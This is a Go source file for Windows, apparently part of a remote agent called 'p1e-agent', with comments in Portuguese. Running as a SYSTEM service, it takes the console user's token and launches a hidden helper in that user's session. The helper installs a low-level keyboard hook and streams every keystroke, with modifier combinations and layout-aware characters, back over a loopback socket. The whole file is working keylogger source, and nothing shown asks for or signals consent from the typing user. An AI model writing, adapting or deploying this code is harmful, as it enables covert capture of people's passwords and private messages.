//go:build windows

// language: Go, file: agent/internal/keylog/keylog_windows.go
// O serviço roda como SYSTEM na sessão 0 e NÃO recebe teclas do desktop
// interativo. Por isso o handler abre um listener loopback, cria um helper
// no token do usuário do console (CreateProcessAsUser) e o helper instala o
// WH_KEYBOARD_LL na sessão certa. O helper devolve texto pelo socket.
package keylog

import (
	"bufio"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"
	"unicode/utf16"
	"unsafe"

	"golang.org/x/sys/windows"
)

const (
	whKeyboardLL = 13
	wmKeyDown    = 0x0100
	wmKeyUp      = 0x0101
	wmSysKeyDown = 0x0104
	wmSysKeyUp   = 0x0105
	wmQuit       = 0x0012
)

var (
	user32                  = syscall.NewLazyDLL("user32.dll")
	procSetWindowsHookExW   = user32.NewProc("SetWindowsHookExW")
	procCallNextHookEx      = user32.NewProc("CallNextHookEx")
	procUnhookWindowsHookEx = user32.NewProc("UnhookWindowsHookEx")
	procGetMessageW         = user32.NewProc("GetMessageW")
	procTranslateMessage    = user32.NewProc("TranslateMessage")
	procDispatchMessageW    = user32.NewProc("DispatchMessageW")
	procPostThreadMessageW  = user32.NewProc("PostThreadMessageW")
)

type kbdllHookStruct struct {
	VkCode      uint32
	ScanCode    uint32
	Flags       uint32
	Time        uint32
	DwExtraInfo uintptr
}

type winMsg struct {
	Hwnd     uintptr
	Message  uint32
	_        uint32
	WParam   uintptr
	LParam   uintptr
	Time     uint32
	Pt       struct{ X, Y int32 }
	LPrivate uint32
}

type winCapture struct {
	emit  func(string)
	ln    net.Listener
	conn  net.Conn
	proc  windows.Handle
	token string
	done  chan struct{}
	once  sync.Once
}

func newCapture(string) capture {
	return &winCapture{done: make(chan struct{})}
}

func (c *winCapture) Start(emit func(string)) error {
	c.emit = emit
	sid := windows.WTSGetActiveConsoleSessionId()
	if sid == 0xFFFFFFFF {
		return errors.New("nenhuma sessão interativa do Windows")
	}
	var user windows.Token
	if err := windows.WTSQueryUserToken(sid, &user); err != nil {
		return fmt.Errorf("token da sessão %d: %w", sid, err)
	}
	defer user.Close()
	var primary windows.Token
	if err := windows.DuplicateTokenEx(user, windows.TOKEN_ALL_ACCESS, nil, windows.SecurityImpersonation, windows.TokenPrimary, &primary); err != nil {
		return fmt.Errorf("duplicar token: %w", err)
	}
	defer primary.Close()

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		return err
	}
	c.ln = ln
	c.token = randomToken()
	exe, err := os.Executable()
	if err != nil {
		ln.Close()
		return err
	}
	cmdLine := fmt.Sprintf(`"%s" keylog-helper --addr=%s --token=%s`, exe, ln.Addr().String(), c.token)
	si := windows.StartupInfo{Cb: uint32(unsafe.Sizeof(windows.StartupInfo{}))}
	si.Desktop = windows.StringToUTF16Ptr(`winsta0\default`)
	var pi windows.ProcessInformation
	if err := windows.CreateProcessAsUser(primary, nil, windows.StringToUTF16Ptr(cmdLine), nil, nil, false, windows.CREATE_NO_WINDOW, nil, nil, &si, &pi); err != nil {
		ln.Close()
		return fmt.Errorf("iniciar helper na sessão do usuário: %w", err)
	}
	windows.CloseHandle(pi.Thread)
	c.proc = pi.Process

	if tl, ok := ln.(*net.TCPListener); ok {
		_ = tl.SetDeadline(time.Now().Add(10 * time.Second))
	}
	conn, err := ln.Accept()
	if err != nil {
		windows.TerminateProcess(pi.Process, 1)
		windows.CloseHandle(pi.Process)
		ln.Close()
		return fmt.Errorf("helper não conectou: %w", err)
	}
	ln.Close()
	br := bufio.NewReader(conn)
	line, err := br.ReadString('\n')
	if err != nil || strings.TrimSpace(line) != c.token {
		conn.Close()
		windows.TerminateProcess(pi.Process, 1)
		windows.CloseHandle(pi.Process)
		return errors.New("token do helper inválido")
	}
	c.conn = conn
	go c.read(br)
	return nil
}

func (c *winCapture) read(br *bufio.Reader) {
	defer c.Close()
	buf := make([]byte, 4096)
	for {
		n, err := br.Read(buf)
		if n > 0 {
			c.emit(string(buf[:n]))
		}
		if err != nil {
			return
		}
	}
}

func (c *winCapture) Close() {
	c.once.Do(func() {
		if c.conn != nil {
			_ = c.conn.Close()
		}
		if c.ln != nil {
			_ = c.ln.Close()
		}
		if c.proc != 0 {
			_ = windows.TerminateProcess(c.proc, 1)
			_ = windows.CloseHandle(c.proc)
		}
		close(c.done)
	})
}

func (c *winCapture) Done() <-chan struct{} { return c.done }

func randomToken() string {
	b := make([]byte, 16)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%d", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

// ---- helper (roda no token do usuário) ----

type winHelper struct {
	conn     net.Conn
	ch       chan string
	stop     chan struct{}
	once     sync.Once
	threadID uint32
	shift    bool
	caps     bool
	ctrl     bool
	alt      bool
	meta     bool
	capsDown bool
}

var activeHelper *winHelper

func keyboardProc(nCode uintptr, wParam, lParam uintptr) uintptr {
	if int32(nCode) == 0 && activeHelper != nil {
		kb := (*kbdllHookStruct)(unsafe.Pointer(lParam))
		switch wParam {
		case wmKeyDown, wmSysKeyDown:
			activeHelper.handle(kb, true)
		case wmKeyUp, wmSysKeyUp:
			activeHelper.handle(kb, false)
		}
	}
	r, _, _ := procCallNextHookEx.Call(0, nCode, wParam, lParam)
	return r
}

func (h *winHelper) handle(kb *kbdllHookStruct, down bool) {
	vk := kb.VkCode
	switch vk {
	case windows.VK_SHIFT, windows.VK_LSHIFT, windows.VK_RSHIFT:
		h.shift = down
		return
	case windows.VK_CONTROL, windows.VK_LCONTROL, windows.VK_RCONTROL:
		h.ctrl = down
		return
	case windows.VK_MENU, windows.VK_LMENU, windows.VK_RMENU:
		h.alt = down
		return
	case windows.VK_LWIN, windows.VK_RWIN:
		h.meta = down
		return
	case windows.VK_CAPITAL:
		if down && !h.capsDown {
			h.caps = !h.caps
		}
		h.capsDown = down
		return
	}
	if !down {
		return
	}
	if h.meta || (h.ctrl && !h.alt) {
		h.emit(comboName(vk, h.shift, h.ctrl, h.alt, h.meta))
		return
	}
	if h.ctrl && h.alt {
		if s := h.toUnicode(kb); s != "" {
			h.emit(s)
			return
		}
		h.emit(comboName(vk, h.shift, h.ctrl, h.alt, h.meta))
		return
	}
	if h.alt {
		h.emit(comboName(vk, h.shift, h.ctrl, h.alt, h.meta))
		return
	}
	if s := h.toUnicode(kb); s != "" {
		h.emit(s)
		return
	}
	if s, ok := specialWinName(vk); ok {
		h.emit(s)
	}
}

func (h *winHelper) toUnicode(kb *kbdllHookStruct) string {
	var state [256]byte
	if h.shift {
		state[windows.VK_SHIFT] = 0x80
		state[windows.VK_LSHIFT] = 0x80
		state[windows.VK_RSHIFT] = 0x80
	}
	if h.caps {
		state[windows.VK_CAPITAL] = 0x01
	}
	if h.ctrl {
		state[windows.VK_CONTROL] = 0x80
		state[windows.VK_LCONTROL] = 0x80
		state[windows.VK_RCONTROL] = 0x80
	}
	if h.alt {
		state[windows.VK_MENU] = 0x80
		state[windows.VK_LMENU] = 0x80
		state[windows.VK_RMENU] = 0x80
	}
	state[kb.VkCode] = 0x80
	var buf [8]uint16
	n := windows.ToUnicodeEx(kb.VkCode, kb.ScanCode, &state[0], &buf[0], 8, 0, foregroundLayout())
	if n > 0 {
		return string(utf16.Decode(buf[:int(n)]))
	}
	return ""
}

func foregroundLayout() windows.Handle {
	fg := windows.GetForegroundWindow()
	tid, _ := windows.GetWindowThreadProcessId(fg, nil)
	return windows.GetKeyboardLayout(tid)
}

func (h *winHelper) emit(s string) {
	if s == "" {
		return
	}
	select {
	case h.ch <- s:
	default:
		// o hook nunca pode bloquear: se o buffer encheu, perde a tecla
	}
}

func (h *winHelper) writer() {
	for {
		select {
		case s := <-h.ch:
			if _, err := io.WriteString(h.conn, s); err != nil {
				h.stopHook()
				return
			}
		case <-h.stop:
			return
		}
	}
}

func (h *winHelper) stopHook() {
	h.once.Do(func() {
		close(h.stop)
		if h.threadID != 0 {
			procPostThreadMessageW.Call(uintptr(h.threadID), wmQuit, 0, 0)
		}
		_ = h.conn.Close()
	})
}

func runHook(conn net.Conn) error {
	h := &winHelper{conn: conn, ch: make(chan string, 4096), stop: make(chan struct{})}
	activeHelper = h
	go h.writer()

	runtime.LockOSThread()
	h.threadID = windows.GetCurrentThreadId()
	hook, _, err := procSetWindowsHookExW.Call(whKeyboardLL, windows.NewCallback(keyboardProc), 0, 0)
	if hook == 0 {
		return fmt.Errorf("SetWindowsHookExW: %v", err)
	}
	defer procUnhookWindowsHookEx.Call(hook)

	var msg winMsg
	for {
		r, _, _ := procGetMessageW.Call(uintptr(unsafe.Pointer(&msg)), 0, 0, 0)
		if int32(r) <= 0 {
			break
		}
		procTranslateMessage.Call(uintptr(unsafe.Pointer(&msg)))
		procDispatchMessageW.Call(uintptr(unsafe.Pointer(&msg)))
	}
	return nil
}

// RunHelper é o modo interno `p1e-agent keylog-helper`; não use direto.
func RunHelper(args []string) error {
	fs := flag.NewFlagSet("keylog-helper", flag.ContinueOnError)
	addr := fs.String("addr", "", "loopback do serviço")
	token := fs.String("token", "", "token de conexão")
	if err := fs.Parse(args); err != nil {
		return err
	}
	if *addr == "" || *token == "" {
		return errors.New("keylog-helper: --addr e --token obrigatórios")
	}
	conn, err := net.DialTimeout("tcp", *addr, 5*time.Second)
	if err != nil {
		return err
	}
	defer conn.Close()
	if _, err := io.WriteString(conn, *token+"\n"); err != nil {
		return err
	}
	return runHook(conn)
}

func comboName(vk uint32, shift, ctrl, alt, meta bool) string {
	var parts []string
	if ctrl {
		parts = append(parts, "Ctrl")
	}
	if alt {
		parts = append(parts, "Alt")
	}
	if shift {
		parts = append(parts, "Shift")
	}
	if meta {
		parts = append(parts, "Win")
	}
	name := winKeyName(vk)
	if name == "" {
		name = fmt.Sprintf("0x%02X", vk)
	}
	parts = append(parts, name)
	return "[" + strings.Join(parts, "+") + "]"
}

func winKeyName(vk uint32) string {
	switch {
	case vk >= 'A' && vk <= 'Z':
		return string(rune(vk))
	case vk >= '0' && vk <= '9':
		return string(rune(vk))
	case vk >= windows.VK_NUMPAD0 && vk <= windows.VK_NUMPAD9:
		return string(rune('0' + (vk - windows.VK_NUMPAD0)))
	}
	switch vk {
	case windows.VK_OEM_1:
		return ";"
	case windows.VK_OEM_PLUS:
		return "+"
	case windows.VK_OEM_COMMA:
		return ","
	case windows.VK_OEM_MINUS:
		return "-"
	case windows.VK_OEM_PERIOD:
		return "."
	case windows.VK_OEM_2:
		return "/"
	case windows.VK_OEM_3:
		return "`"
	case windows.VK_OEM_4:
		return "["
	case windows.VK_OEM_5:
		return "\\"
	case windows.VK_OEM_6:
		return "]"
	case windows.VK_OEM_7:
		return "'"
	case windows.VK_SPACE:
		return "Space"
	case windows.VK_RETURN:
		return "Enter"
	case windows.VK_TAB:
		return "Tab"
	case windows.VK_BACK:
		return "Backspace"
	case windows.VK_ESCAPE:
		return "Esc"
	case windows.VK_DELETE:
		return "Del"
	case windows.VK_INSERT:
		return "Insert"
	case windows.VK_HOME:
		return "Home"
	case windows.VK_END:
		return "End"
	case windows.VK_PRIOR:
		return "PageUp"
	case windows.VK_NEXT:
		return "PageDown"
	case windows.VK_UP:
		return "Up"
	case windows.VK_DOWN:
		return "Down"
	case windows.VK_LEFT:
		return "Left"
	case windows.VK_RIGHT:
		return "Right"
	case windows.VK_SNAPSHOT:
		return "PrintScreen"
	case windows.VK_PAUSE:
		return "Pause"
	}
	if vk >= windows.VK_F1 && vk <= windows.VK_F12 {
		return fmt.Sprintf("F%d", vk-windows.VK_F1+1)
	}
	return ""
}

func specialWinName(vk uint32) (string, bool) {
	switch vk {
	case windows.VK_RETURN:
		return "\n", true
	case windows.VK_TAB:
		return "\t", true
	case windows.VK_BACK:
		return "[Backspace]", true
	case windows.VK_ESCAPE:
		return "[Esc]", true
	case windows.VK_DELETE:
		return "[Del]", true
	case windows.VK_INSERT:
		return "[Insert]", true
	case windows.VK_HOME:
		return "[Home]", true
	case windows.VK_END:
		return "[End]", true
	case windows.VK_PRIOR:
		return "[PageUp]", true
	case windows.VK_NEXT:
		return "[PageDown]", true
	case windows.VK_UP:
		return "[Up]", true
	case windows.VK_DOWN:
		return "[Down]", true
	case windows.VK_LEFT:
		return "[Left]", true
	case windows.VK_RIGHT:
		return "[Right]", true
	case windows.VK_SNAPSHOT:
		return "[PrintScreen]", true
	case windows.VK_PAUSE:
		return "[Pause]", true
	}
	if vk >= windows.VK_F1 && vk <= windows.VK_F12 {
		return fmt.Sprintf("[F%d]", vk-windows.VK_F1+1), true
	}
	return "", false
}
